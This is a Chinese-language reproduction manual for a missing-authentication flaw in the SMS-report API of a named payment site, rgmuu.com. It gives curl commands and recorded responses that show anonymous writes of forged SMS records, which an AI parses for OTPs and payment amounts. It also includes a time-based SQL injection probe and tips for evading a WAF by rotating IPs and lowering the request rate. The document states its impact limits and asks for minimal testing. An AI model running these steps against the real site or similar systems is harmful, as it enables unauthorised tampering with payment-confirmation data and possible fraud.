# rgmuu.com POST /api/sms/report 缺失鉴权 —— 匿名写入短信监控记录（复现手册）

## 目标形态
- 支付/代付平台自带的短信监控模块：设备侧（App/短信转发端）把收到的短信上报到
  `POST /api/sms/report`，服务端入库后由 AI 解析 OTP、交易到账金额（otp / credit_amount）。
- 管理端用 `/api/sms/query`（列表）、`/api/sms/exportExcel`（导出）查看这些记录。
- 前端页面有「手动添加短信」入口，它调用的正是同一个 `/api/sms/report`。

## 前置条件
- 能直连目标 HTTPS（本机有系统代理时加 `--noproxy '*'`）。
- 无需任何账号 / Cookie / Token / 监控密码 / 签名。
- `Content-Type: application/json`。

## 步骤与判据（全部只读探路 + 一次无害写入）

### 1) 空体基线：确认没被鉴权拦截
```bash
curl -sS --noproxy '*' -X POST 'https://<HOST>/api/sms/report' \
  -H 'Content-Type: application/json' -d '{}'
```
实测回显：
```json
{"code":30001,"level":"user","msg":"设备标识不能为空","ok":false,"data":null,"dataType":1}
```
要点：返回的是**参数校验错误**而不是登录错误 —— 说明请求已经进入业务逻辑，
鉴权层根本没生效。这一步是"是否值得继续"的分水岭。

### 2) 主判据：匿名写入
```bash
curl -sS --noproxy '*' -X POST 'https://<HOST>/api/sms/report' \
  -H 'Content-Type: application/json' \
  -d '{"deviceIdentifier":"probe-<随机串>","phoneNumber":"9999999999","content":"probe"}'
```
实测回显：
```json
{"code":0,"level":null,"msg":"操作成功","ok":true,"data":null,"dataType":1}
```
`code:0 / ok:true` 即匿名写入成立。`deviceIdentifier` 任意字符串、`content` 可达 200KB、
`phoneNumber` 任意值（未校验归属）都能落库。

### 3) 旁证：同组接口强制登录（证明是本端点特有缺口，而非全局匿名）
```bash
curl -sS --noproxy '*' -X POST 'https://<HOST>/api/sms/query'       -H 'Content-Type: application/json' -d '{}'
curl -sS --noproxy '*' -X POST 'https://<HOST>/api/sms/exportExcel' -H 'Content-Type: application/json' -d '{}'
```
两者均返回：
```json
{"code":30007,"level":"user","msg":"您还未登录或登录失效，请重新登录！"}
```
结论：读链路有鉴权、写链路没有 —— 典型的"只给管理端加了拦截器，设备上报口被放行"。

### 4) 注入排除（决定定级：数据伪造 vs SQL 注入）
```bash
curl -sS --noproxy '*' -X POST 'https://<HOST>/api/sms/report' \
  -H 'Content-Type: application/json' \
  -d '{"deviceIdentifier":"p'\'' AND SLEEP(5)-- -"}'
```
实测：仍返回 `{"code":0,"msg":"操作成功"}`，耗时 6.59s，基线 4.55/6.02s，无线性差；
单引号、反斜杠、UNION 均无 SQL 报错。判定为**参数化写入**，影响限定为数据伪造。

## 影响边界（必须如实写）
- 成立：未授权的写入面，可匿名向短信监控库注入任意设备标识/号码/内容的伪造短信。
  该库被 AI 用于提取 OTP 与到账金额，因此存在污染风控/自动确认判据的可能性。
- 未证实：没有取得任何读取回显（`/api/sms/query`、`/exportExcel` 均 30007），
  无法确认注入的记录是否真被 AI 采纳、是否影响资金自动确认；也没有走到提现/代付。
- 因此该条**不得**写成"可读取他人短信""可劫持 OTP""已出金"。

## 失败常见原因
1. `30007 您还未登录` → 目标已修复，或打到另一套需要登录的部署/网关。
2. 404/405 → 端点只收 POST+JSON；先从前端 bundle 搜 `/api/sms/report` 确认真实路径与前缀。
3. 403/WAF → 该接口正常不需要任何头，优先换出口 IP 并降频，而不是加伪造 Cookie。
4. 本机系统代理导致 5xx/空体 → 一律 `--noproxy '*'` 后再判。

## 纪律
这是真实写接口。验证只写自有随机 `deviceIdentifier` 与占位号码，单条即可，不要批量灌库、
不要伪造真实用户的交易/OTP 短信内容。
